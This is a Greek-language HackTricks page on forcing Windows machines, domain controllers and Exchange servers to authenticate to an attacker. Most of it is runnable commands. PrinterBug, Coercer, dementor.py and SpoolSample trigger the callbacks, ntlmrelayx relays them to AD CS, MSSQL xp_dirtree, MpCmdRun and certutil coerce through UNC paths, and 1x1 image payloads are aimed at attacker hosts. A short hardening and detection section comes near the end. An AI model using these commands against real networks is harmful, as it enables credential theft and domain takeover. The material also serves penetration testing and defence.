# <span class="translation-source-anchor" id="force-ntlm-privileged-authentication"></span>Εξαναγκασμός προνομιακής αυθεντικοποίησης NTLM

{{#include ../../banners/hacktricks-training.md}}

## SharpSystemTriggers

Το [**SharpSystemTriggers**](https://github.com/cube0x0/SharpSystemTriggers) είναι μια **συλλογή** από **εναύσματα απομακρυσμένης αυθεντικοποίησης** , γραμμένα σε C# με χρήση του μεταγλωττιστή MIDL, ώστε να αποφεύγονται οι εξαρτήσεις από τρίτους.

## <span class="translation-source-anchor" id="spooler-service-abuse"></span>Κατάχρηση της υπηρεσίας Spooler

Αν η υπηρεσία _**Print Spooler**_ είναι **ενεργοποιημένη,** μπορείτε να χρησιμοποιήσετε γνωστά διαπιστευτήρια AD για να **ζητήσετε** από τον διακομιστή εκτυπώσεων του ελεγκτή τομέα μια **ενημέρωση** για τις νέες εργασίες εκτύπωσης και απλώς να της πείτε να **στείλει την ειδοποίηση σε κάποιο σύστημα**.\
Όταν ο εκτυπωτής στέλνει την ειδοποίηση σε αυθαίρετα συστήματα, πρέπει να **αυθεντικοποιηθεί έναντι** αυτού του **συστήματος**. Επομένως, ένας εισβολέας μπορεί να κάνει την υπηρεσία _**Print Spooler**_ να αυθεντικοποιηθεί έναντι ενός αυθαίρετου συστήματος, και η υπηρεσία θα **χρησιμοποιήσει τον λογαριασμό υπολογιστή** σε αυτήν την αυθεντικοποίηση.

Στο παρασκήνιο, το κλασικό τέχνασμα **PrinterBug** καταχράται το **`RpcRemoteFindFirstPrinterChangeNotificationEx`** μέσω του **`\\PIPE\\spoolss`**. Ο εισβολέας ανοίγει αρχικά έναν χειριστή εκτυπωτή/διακομιστή και στη συνέχεια παρέχει ένα πλαστό όνομα πελάτη στο `pszLocalMachine`, ώστε το spooler του στόχου να δημιουργήσει ένα κανάλι ειδοποιήσεων **προς τον κεντρικό υπολογιστή που ελέγχει ο εισβολέας**. Γι' αυτό το αποτέλεσμα είναι **εξαναγκασμός εξερχόμενης αυθεντικοποίησης** και όχι άμεση εκτέλεση κώδικα.<sup>[[2]](#references)</sup>\
Αν αναζητάτε **RCE/LPE** στο ίδιο το spooler, δείτε το [PrintNightmare](printnightmare.md). Αυτή η σελίδα εστιάζει στον **εξαναγκασμό αυθεντικοποίησης και στην αναμετάδοση**.

### <span class="translation-source-anchor" id="finding-windows-servers-on-the-domain"></span>Εύρεση διακομιστών Windows στον τομέα

Χρησιμοποιήστε το PowerShell για να καταγράψετε τους κεντρικούς υπολογιστές Windows. Οι διακομιστές είναι συνήθως οι στόχοι υψηλότερης προτεραιότητας, επομένως εστιάστε πρώτα σε αυτούς:

```bash
Get-ADComputer -Filter {(OperatingSystem -like "*Windows Server*") -and (Enabled -eq $true)} -Properties DNSHostName |
  Select-Object -ExpandProperty DNSHostName > servers.txt
```

### <span class="translation-source-anchor" id="finding-spooler-services-listening"></span>Εύρεση υπηρεσιών Spooler που ακούν

Χρησιμοποιώντας μια ελαφρώς τροποποιημένη έκδοση του [SpoolerScanner](https://github.com/NotMedic/NetNTLMtoSilverTicket) του @mysmartlogin (Vincent Le Toux), ελέγξτε αν η υπηρεσία Spooler ακούει:

```bash
. .\Get-SpoolStatus.ps1
ForEach ($server in Get-Content servers.txt) {Get-SpoolStatus $server}
```

Μπορείτε επίσης να χρησιμοποιήσετε το `rpcdump.py` σε Linux και να αναζητήσετε το πρωτόκολλο **MS-RPRN** :

```bash
rpcdump.py DOMAIN/USER:PASSWORD@SERVER.DOMAIN.COM | grep MS-RPRN
```

Ή να δοκιμάσετε γρήγορα κεντρικούς υπολογιστές από Linux με το **NetExec/CrackMapExec**:

```bash
nxc smb targets.txt -u user -p password -M spooler
```

Αν θέλετε να **απαριθμήσετε τις επιφάνειες εξαναγκασμού αυθεντικοποίησης** , αντί να ελέγξετε απλώς αν υπάρχει το τελικό σημείο του spooler, χρησιμοποιήστε τη **λειτουργία σάρωσης του Coercer**:<sup>[[5]](#references)</sup>

```bash
coercer scan -u user -p password -d domain -t TARGET --filter-protocol-name MS-RPRN
coercer scan -u user -p password -d domain -t TARGET --filter-pipe-name spoolss
```

Αυτό είναι χρήσιμο, επειδή η εμφάνιση του τελικού σημείου στο EPM δείχνει μόνο ότι είναι καταχωρισμένη η διεπαφή RPC εκτύπωσης. **Δεν** εγγυάται ότι όλες οι μέθοδοι εξαναγκασμού αυθεντικοποίησης είναι προσβάσιμες με τα τρέχοντα προνόμιά σας ή ότι ο κεντρικός υπολογιστής θα δημιουργήσει μια αξιοποιήσιμη ροή αυθεντικοποίησης.

### <span class="translation-source-anchor" id="ask-the-service-to-authenticate-against-an-arbitrary-host"></span>Ζητήστε από την υπηρεσία να αυθεντικοποιηθεί έναντι ενός αυθαίρετου κεντρικού υπολογιστή

Μπορείτε να μεταγλωττίσετε το [SpoolSample από το αρχικό αποθετήριο](https://github.com/leechristensen/SpoolSample).

```bash
SpoolSample.exe <TARGET> <RESPONDERIP>
```

ή να χρησιμοποιήσετε το [**dementor.py του 3xocyte**](https://github.com/NotMedic/NetNTLMtoSilverTicket) ή το [**printerbug.py**](https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py) αν χρησιμοποιείτε Linux

```bash
python dementor.py -d domain -u username -p password <RESPONDERIP> <TARGET>
printerbug.py 'domain/username:password'@<Printer IP> <RESPONDERIP>
```

Με το **Coercer**, μπορείτε να στοχεύσετε απευθείας τις διεπαφές του spooler και να αποφύγετε τις εικασίες σχετικά με το ποια μέθοδο RPC είναι εκτεθειμένη:<sup>[[5]](#references)</sup>

```bash
coercer coerce -u user -p password -d domain -t TARGET -l LISTENER --filter-protocol-name MS-RPRN
coercer coerce -u user -p password -d domain -t TARGET -l LISTENER --filter-method-name RpcRemoteFindFirstPrinterChangeNotificationEx
```

### <span class="translation-source-anchor" id="modern-rpc-over-tcp-callbacks"></span>Σύγχρονες κλήσεις επανάκλησης RPC μέσω TCP

Μην υποθέτετε ότι μια επιτυχής κλήση `RpcRemoteFindFirstPrinterChangeNotificationEx` πρέπει να δημιουργήσει κίνηση στο TCP/445. **Τα Windows 11 22H2 και νεότερες εκδόσεις χρησιμοποιούν από προεπιλογή RPC μέσω TCP για τις επικοινωνίες εκτύπωσης**; Το RPC μέσω επώνυμων διοχετεύσεων είναι απενεργοποιημένο, εκτός αν κάποια πολιτική ή η ρύθμιση `RpcUseNamedPipeProtocol=1` το επανενεργοποιήσει. Επομένως, παλαιού τύπου ακροατές που υποστηρίζουν μόνο SMB ενδέχεται να αναφέρουν ότι στάλθηκε το έναυσμα, χωρίς όμως να λάβουν ποτέ την κλήση επανάκλησης. Η Microsoft τεκμηριώνει τη χρήση του TCP/135 (Endpoint Mapper) μαζί με δυναμικές θύρες RPC για τις συνήθεις επικοινωνίες εκτύπωσης μέσω RPC, ενώ οι οργανισμοί μπορούν να περιορίσουν αυτό το εύρος ή να επιλέξουν μια σταθερή θύρα RPC εκτύπωσης.<sup>[[10]](#references)</sup>

Οι τρέχουσες εκδόσεις του **Impacket `ntlmrelayx.py`** περιλαμβάνουν διακομιστή αναμετάδοσης RPC και έναν μικρό Endpoint Mapper, ενεργοποιημένο από προεπιλογή στο TCP/135. Αυτή η υποστήριξη ενσωματώθηκε τον Ιούνιο του 2025, ειδικά με μια επιδεικνυόμενη αλυσίδα PrinterBug προς AD CS, επιτρέποντας την αναμετάδοση της πιστοποιημένης κλήσης επανάκλησης RPC ακόμη κι όταν το θύμα δεν επιστρέφει σε SMB/WebDAV.<sup>[[11]](#references)</sup>

Η υποστήριξη αναμετάδοσης RPC/EPM περιλαμβάνεται στο **Impacket 0.13.0 και νεότερες εκδόσεις**. Πριν διερευνήσετε γιατί δεν υπάρχει ακροατής TCP/135, βεβαιωθείτε ότι δεν εκτελείται κάποια παλαιότερη συσκευασμένη έκδοση του `ntlmrelayx.py`· η έξοδος βοήθειας θα πρέπει να εμφανίζει και τις δύο επιλογές διακομιστή RPC.<sup>[[12]](#references)</sup>

```bash
python3 -m pip show impacket | grep '^Version:'
ntlmrelayx.py -h | grep -E -- '--rpc-port|--no-rpc-server'
```

```bash
# Recent Impacket: the RPC/EPM listener starts automatically on TCP/135
# Use --template DomainController instead when coercing a DC
sudo ntlmrelayx.py -t 'http://ca.corp.local/certsrv/certfnsh.asp' \
  --adcs --template Machine -smb2support

# Trigger after the listener is ready; use a name/address reachable by the victim
printerbug.py 'corp.local/user:password'@TARGET ATTACKER_FQDN
```

Αναζητήστε τα μηνύματα `Setting up RPC Server on port 135` και `RPCD: Received connection` στην έξοδο της αναμετάδοσης. Αν η κλήση RPC επιστρέφει αναμενόμενο σφάλμα, αλλά τίποτα δεν φτάνει στον ακροατή, ελέγξτε την πολιτική μεταφοράς RPC εκτύπωσης του θύματος, το εξερχόμενο φιλτράρισμα, την επίλυση DNS και αν κάποια άλλη διεργασία χρησιμοποιεί ήδη το TCP/135. Βεβαιωθείτε επίσης ότι το `ntlmrelayx` δεν εκκινήθηκε με την επιλογή `--no-rpc-server`.

### <span class="translation-source-anchor" id="forcing-http-instead-of-smb-with-webclient"></span>Εξαναγκασμός χρήσης HTTP αντί για SMB με το WebClient

Σε συστήματα που εξακολουθούν να χρησιμοποιούν **RPC μέσω επώνυμων διοχετεύσεων** (παλαιότερες εκδόσεις ή συμπεριφορά που έχει αποκατασταθεί μέσω πολιτικής), το κλασικό PrinterBug συνήθως προκαλεί έλεγχο ταυτότητας **SMB** προς το `\\attacker\share`, κάτι που εξακολουθεί να είναι χρήσιμο για **καταγραφή**, **αναμετάδοση προς στόχους HTTP** ή **αναμετάδοση όταν δεν είναι ενεργοποιημένη η υπογραφή SMB**.\
Ωστόσο, η αναμετάδοση **SMB προς SMB** συχνά εμποδίζεται από την **υπογραφή SMB**, γι’ αυτό οι χειριστές μπορεί να προτιμούν να εξαναγκάσουν τον έλεγχο ταυτότητας μέσω **HTTP/WebDAV** . Αυτό δεν αποτελεί εναλλακτική λύση για τη συμπεριφορά RPC μέσω TCP που περιγράφηκε παραπάνω.

Αν στον στόχο εκτελείται η υπηρεσία **WebClient** , ο ακροατής μπορεί να καθοριστεί με τέτοιο τρόπο ώστε τα Windows να χρησιμοποιήσουν **WebDAV μέσω HTTP**:

```bash
printerbug.py 'domain/username:password'@TARGET 'ATTACKER@80/share'
coercer coerce -u user -p password -d domain -t TARGET -l ATTACKER --http-port 80 --filter-protocol-name MS-RPRN
```

Αυτό είναι ιδιαίτερα χρήσιμο όταν συνδυάζεται με το **`ntlmrelayx --adcs`** ή άλλους στόχους αναμετάδοσης HTTP, επειδή αποφεύγεται η εξάρτηση από τη δυνατότητα αναμετάδοσης SMB στη σύνδεση που εξαναγκάστηκε. Η σημαντική επιφύλαξη είναι ότι **το WebClient πρέπει να εκτελείται** στον υπολογιστή του θύματος, ώστε να λειτουργήσει η παραλλαγή HTTP/WebDAV.

### <span class="translation-source-anchor" id="combining-with-unconstrained-delegation"></span>Συνδυασμός με απεριόριστη ανάθεση

Αν ένας εισβολέας έχει παραβιάσει έναν υπολογιστή που έχει ρυθμιστεί για [απεριόριστη ανάθεση](unconstrained-delegation.md), μπορεί να **εξαναγκάσει τον εκτυπωτή να πιστοποιηθεί στον συγκεκριμένο υπολογιστή**. Στη συνέχεια, το **TGT** του λογαριασμού υπολογιστή του εκτυπωτή αποθηκεύεται προσωρινά στη μνήμη του κεντρικού υπολογιστή με απεριόριστη ανάθεση, όπου ο εισβολέας μπορεί να το ανακτήσει και να το επαναχρησιμοποιήσει με την τεχνική [Pass the Ticket](pass-the-ticket.md).

### <span class="translation-source-anchor" id="detection-and-hardening-notes"></span>Σημειώσεις για τον εντοπισμό και την ενίσχυση της ασφάλειας

Ο πιο αξιόπιστος τρόπος για να καταργήσετε το PrinterBug από έναν ελεγκτή τομέα, PAW ή διακομιστή που δεν εκτυπώνει είναι να διακόψετε και να απενεργοποιήσετε την υπηρεσία Spooler. Όπου απαιτείται εκτύπωση, ενισχύστε την ασφάλεια κάθε πιθανού προορισμού αναμετάδοσης (υπογραφή διακομιστή SMB, υπογραφή LDAP/δέσμευση καναλιού και EPA σε υπηρεσίες HTTP όπως το AD CS), αντί να υποθέτετε ότι αρκεί ο αποκλεισμός του TCP/445 στη διαδρομή της κλήσης επανάκλησης.<sup>[[1]](#references)</sup>

```powershell
Stop-Service Spooler -Force
Set-Service Spooler -StartupType Disabled
```

Αν ο κεντρικός υπολογιστής εξακολουθεί να χρειάζεται **τοπική εκτύπωση**, ένας πιο περιορισμένος έλεγχος είναι το GPO `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`. Αυτό εμποδίζει την υπηρεσία ουράς εκτύπωσης να δέχεται συνδέσεις απομακρυσμένων πελατών (και κοινή χρήση εκτυπωτών), ενώ αφήνει την υπηρεσία διαθέσιμη τοπικά· επανεκκινήστε την υπηρεσία ουράς εκτύπωσης αφού εφαρμόσετε τη ρύθμιση και, στη συνέχεια, επαναλάβετε τους παραπάνω ελέγχους προσβασιμότητας του MS-RPRN.<sup>[[13]](#references)</sup>

Ο εντοπισμός θα πρέπει να συσχετίζει μια πιστοποιημένη κλήση προς το UUID του MS-RPRN `12345678-1234-abcd-ef00-0123456789ab`, ιδίως τις opnum 62/65 με τιμή επανάκλησης που δεν είναι τοπική, και μια άμεση εξερχόμενη σύνδεση SMB, HTTP ή RPC από τον κεντρικό υπολογιστή της υπηρεσίας ουράς εκτύπωσης. Καθορίστε ως βασική γραμμή τα **ζεύγη UUID διεπαφής/opnum και προέλευσης/προορισμού**, όχι μόνο την πρόσβαση στο `\PIPE\spoolss`, επειδή οι σύγχρονες στοίβες εκτύπωσης μπορεί να χρησιμοποιούν RPC μέσω TCP για την επανάκληση.<sup>[[1]](#references)[[10]](#references)[[11]](#references)</sup>

## <span class="translation-source-anchor" id="rpc-force-authentication"></span>Εξαναγκασμός ελέγχου ταυτότητας RPC

[Εξαναγκαστής](https://github.com/p0dalirius/Coercer)<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="rpc-unc-path-coercion-matrix-interfacesopnums-that-trigger-outbound-auth"></span>Πίνακας εξαναγκασμού μέσω διαδρομής UNC RPC (διεπαφές/opnum που ενεργοποιούν εξερχόμενη πιστοποίηση)
- MS-RPRN (Απομακρυσμένο πρωτόκολλο συστήματος εκτύπωσης)
  - Αγωγός: \\PIPE\\spoolss
  - UUID διεπαφής: 12345678-1234-abcd-ef00-0123456789ab
  - Opnum: 62 RpcRemoteFindFirstPrinterChangeNotification· 65 RpcRemoteFindFirstPrinterChangeNotificationEx
  - Εργαλεία: PrinterBug / SpoolSample / Coercer<sup>[[1]](#references)[[6]](#references)</sup>
- MS-PAR (Ασύγχρονο απομακρυσμένο σύστημα εκτύπωσης)
  - Αγωγός: \\PIPE\\spoolss
  - UUID διεπαφής: 76f03f96-cdfd-44fc-a22c-64950a001209
  - Σημειώσεις: ασύγχρονη διεπαφή εκτύπωσης στον ίδιο αγωγό της υπηρεσίας ουράς εκτύπωσης· χρησιμοποιήστε το Coercer για να απαριθμήσετε τις προσβάσιμες μεθόδους σε έναν δεδομένο κεντρικό υπολογιστή<sup>[[1]](#references)[[6]](#references)</sup>
- MS-EFSR (Απομακρυσμένο πρωτόκολλο κρυπτογραφημένου συστήματος αρχείων)
  - Αγωγοί: \\PIPE\\efsrpc (επίσης μέσω \\PIPE\\lsarpc, \\PIPE\\samr, \\PIPE\\lsass, \\PIPE\\netlogon)
  - UUID διεπαφών: c681d488-d850-11d0-8c52-00c04fd90f7e ; df1941c5-fe89-4e79-bf10-463657acf44d
  - Opnum που χρησιμοποιούνται συχνά καταχρηστικά: 0, 4, 5, 6, 7, 12, 13, 15, 16
  - Εργαλείο: PetitPotam<sup>[[1]](#references)[[6]](#references)[[7]](#references)</sup>
- MS-DFSNM (Διαχείριση χώρων ονομάτων DFS)
  - Αγωγός: \\PIPE\\netdfs
  - UUID διεπαφής: 4fc742e0-4a10-11cf-8273-00aa004ae673
  - Opnums: 12 NetrDfsAddStdRoot· 13 NetrDfsRemoveStdRoot
  - Εργαλείο: DFSCoerce<sup>[[1]](#references)[[6]](#references)[[8]](#references)</sup>
- MS-FSRVP (Απομακρυσμένο VSS διακομιστή αρχείων)
  - Αγωγός: \\PIPE\\FssagentRpc
  - UUID διεπαφής: a8e0653c-2744-4389-a61d-7373df8b2292
  - Opnums: 8 IsPathSupported· 9 IsPathShadowCopied
  - Εργαλείο: ShadowCoerce<sup>[[1]](#references)[[6]](#references)[[9]](#references)</sup>
- MS-EVEN (Απομακρυσμένη διαχείριση αρχείου καταγραφής συμβάντων)
  - Αγωγός: \\PIPE\\even
  - UUID διεπαφής: 82273fdc-e32a-18c3-3f78-827929dc23ea
  - Opnum: 9 ElfrOpenBELW
  - Εργαλείο: CheeseOunce<sup>[[1]](#references)</sup>

Σημείωση: Αυτές οι μέθοδοι δέχονται παραμέτρους που μπορούν να περιέχουν μια διαδρομή UNC (π.χ. `\\attacker\share`). Κατά την επεξεργασία τους, τα Windows πραγματοποιούν έλεγχο ταυτότητας (στο πλαίσιο υπολογιστή/χρήστη) σε αυτήν την UNC, επιτρέποντας την καταγραφή ή αναμετάδοση NetNTLM.\
Για κατάχρηση του spooler, το **MS-RPRN opnum 65** παραμένει η συνηθέστερη και καλύτερα τεκμηριωμένη τεχνική, επειδή η προδιαγραφή του πρωτοκόλλου δηλώνει ρητά ότι ο διακομιστής δημιουργεί ένα κανάλι ειδοποιήσεων πίσω στον πελάτη που καθορίζεται από το `pszLocalMachine`.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="ms-even-elfropenbelw-opnum-9-coercion"></span>MS-EVEN: εξαναγκασμός ElfrOpenBELW (opnum 9)
- Διεπαφή: MS-EVEN μέσω \\PIPE\\even (UUID διεπαφής 82273fdc-e32a-18c3-3f78-827929dc23ea)<sup>[[3]](#references)</sup>
- Υπογραφή κλήσης: ElfrOpenBELW(UNCServerName, BackupFileName="\\\\attacker\\share\\backup.evt", MajorVersion=1, MinorVersion=1, LogHandle)<sup>[[4]](#references)</sup>
- Αποτέλεσμα: ο στόχος επιχειρεί να ανοίξει την παρεχόμενη διαδρομή αντιγράφου ασφαλείας του αρχείου καταγραφής και πραγματοποιεί έλεγχο ταυτότητας στο UNC που ελέγχεται από τον εισβολέα.<sup>[[1]](#references)</sup>
- Πρακτική χρήση: εξαναγκασμός περιουσιακών στοιχείων Tier 0 (DC/RODC/Citrix κ.λπ.) να εκπέμψουν NetNTLM και, στη συνέχεια, αναμετάδοσή του σε τελικά σημεία AD CS (σενάρια ESC8/ESC11) ή σε άλλες προνομιούχες υπηρεσίες.<sup>[[1]](#references)</sup>

## PrivExchange

Η επίθεση `PrivExchange` οφείλεται σε ένα ελάττωμα που εντοπίστηκε στη **λειτουργία `PushSubscription` του Exchange Server**. Αυτή η λειτουργία επιτρέπει σε οποιονδήποτε χρήστη του τομέα που διαθέτει γραμματοκιβώτιο να εξαναγκάσει τον διακομιστή Exchange να πραγματοποιήσει έλεγχο ταυτότητας σε οποιονδήποτε κεντρικό υπολογιστή που παρέχεται από τον πελάτη μέσω HTTP.

Από προεπιλογή, η **υπηρεσία Exchange εκτελείται ως SYSTEM** και διαθέτει υπερβολικά δικαιώματα (συγκεκριμένα, έχει **δικαιώματα WriteDacl στον τομέα πριν από την αθροιστική ενημέρωση του 2019**). Αυτό το ελάττωμα μπορεί να αξιοποιηθεί για να καταστεί δυνατή η **αναμετάδοση πληροφοριών στο LDAP και στη συνέχεια η εξαγωγή της βάσης δεδομένων NTDS του τομέα**. Σε περιπτώσεις όπου δεν είναι δυνατή η προώθηση στο LDAP, αυτή η ευπάθεια μπορεί και πάλι να χρησιμοποιηθεί για προώθηση και έλεγχο ταυτότητας σε άλλους κεντρικούς υπολογιστές εντός του τομέα. Η επιτυχής εκμετάλλευση αυτής της επίθεσης παρέχει άμεση πρόσβαση στον διαχειριστή του τομέα μέσω οποιουδήποτε λογαριασμού χρήστη του τομέα με έλεγχο ταυτότητας.

## <span class="translation-source-anchor" id="inside-windows"></span>Μέσα στα Windows

Αν βρίσκεστε ήδη μέσα στο μηχάνημα Windows, μπορείτε να εξαναγκάσετε τα Windows να συνδεθούν σε έναν διακομιστή χρησιμοποιώντας προνομιούχους λογαριασμούς με:

### Defender MpCmdRun

```bash
C:\ProgramData\Microsoft\Windows Defender\platform\4.18.2010.7-0\MpCmdRun.exe -Scan -ScanType 3 -File \\<YOUR IP>\file.txt
```

### MSSQL

```sql
EXEC xp_dirtree '\\10.10.17.231\pwn', 1, 1
```

[MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner)

```shell
# Issuing NTLM relay attack on the SRV01 server
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on the local server with custom command
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250
```

Ή χρησιμοποιήστε αυτήν την άλλη τεχνική: [https://github.com/p0dalirius/MSSQL-Analysis-Coerce](https://github.com/p0dalirius/MSSQL-Analysis-Coerce)

### Certutil

Είναι δυνατό να χρησιμοποιηθεί το lolbin certutil.exe (δυαδικό αρχείο υπογεγραμμένο από τη Microsoft) για να εξαναγκαστεί ο έλεγχος ταυτότητας NTLM:

```bash
certutil.exe -syncwithWU  \\127.0.0.1\share
```

## <span class="translation-source-anchor" id="html-injection"></span>Έγχυση HTML

### <span class="translation-source-anchor" id="via-email"></span>Μέσω email

Αν γνωρίζετε τη **διεύθυνση email** του χρήστη που συνδέεται σε ένα μηχάνημα το οποίο θέλετε να παραβιάσετε, μπορείτε απλώς να του στείλετε ένα **email με εικόνα 1x1** , όπως

```html
<img src="\\10.10.17.231\test.ico" height="1" width="1" />
```

Όταν το θύμα το ανοίξει, τα Windows επιχειρούν να πραγματοποιήσουν έλεγχο ταυτότητας.

### MitM

Αν μπορείτε να πραγματοποιήσετε επίθεση MitM και να εισαγάγετε HTML σε μια σελίδα που βλέπει το θύμα, δοκιμάστε να εισαγάγετε μια εικόνα, όπως:

```html
<img src="\\10.10.17.231\test.ico" height="1" width="1" />
```

## <span class="translation-source-anchor" id="other-ways-to-force-and-phish-ntlm-authentication"></span>Άλλοι τρόποι εξαναγκασμού και υποκλοπής ελέγχου ταυτότητας NTLM


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

## <span class="translation-source-anchor" id="cracking-ntlmv1"></span>Παραβίαση κωδικών NTLMv1

Αν μπορείτε να υποκλέψετε [προκλήσεις NTLMv1, δείτε εδώ πώς να τις παραβιάσετε](../ntlm/index.html#ntlmv1-attack).\
_Να θυμάστε ότι για να παραβιάσετε το NTLMv1, πρέπει να ορίσετε την πρόκληση του Responder σε "1122334455667788"_



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Unit 42 – Ο εξαναγκασμός ελέγχου ταυτότητας συνεχίζει να εξελίσσεται](https://unit42.paloaltonetworks.com/authentication-coercion/)
- [2] [Microsoft – MS-RPRN: RpcRemoteFindFirstPrinterChangeNotificationEx (Αριθμός λειτουργίας 65)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-rprn/eb66b221-1c1f-4249-b8bc-c5befec2314d)
- [3] [Microsoft – MS-EVEN: Πρωτόκολλο απομακρυσμένης καταγραφής συμβάντων](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-even/55b13664-f739-4e4e-bd8d-04eeda59d09f)
- [4] [Microsoft – MS-EVEN: ElfrOpenBELW (Αριθμός λειτουργίας 9)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-even/4db1601c-7bc2-4d5c-8375-c58a6f8fc7e1)
- [5] [p0dalirius – Coercer](https://github.com/p0dalirius/Coercer)
- [6] [p0dalirius – μέθοδοι εξαναγκασμένου ελέγχου ταυτότητας στα Windows](https://github.com/p0dalirius/windows-coerced-authentication-methods)
- [7] [PetitPotam (MS-EFSR)](https://github.com/topotam/PetitPotam)
- [8] [DFSCoerce (MS-DFSNM)](https://github.com/Wh04m1001/DFSCoerce)
- [9] [ShadowCoerce (MS-FSRVP)](https://github.com/ShutdownRepo/ShadowCoerce)
- [10] [Microsoft – ενημερώσεις σύνδεσης RPC για εκτύπωση στα Windows 11](https://learn.microsoft.com/en-us/troubleshoot/windows-client/printing/windows-11-rpc-connection-updates-for-print)
- [11] [Fortra Impacket – διακομιστής αναμετάδοσης RPC και Endpoint Mapper για το ntlmrelayx](https://github.com/fortra/impacket/pull/1974)
- [12] [Έκδοση Fortra Impacket 0.13.0](https://github.com/fortra/impacket/releases/tag/impacket_0_13_0)
- [13] [Microsoft – Policy CSP: Να επιτρέπεται στον ουρά εκτύπωσης να αποδέχεται συνδέσεις πελατών](https://learn.microsoft.com/en-us/windows/client-management/mdm/policy-csp-admx-printing2)
{{#include ../../banners/hacktricks-training.md}}
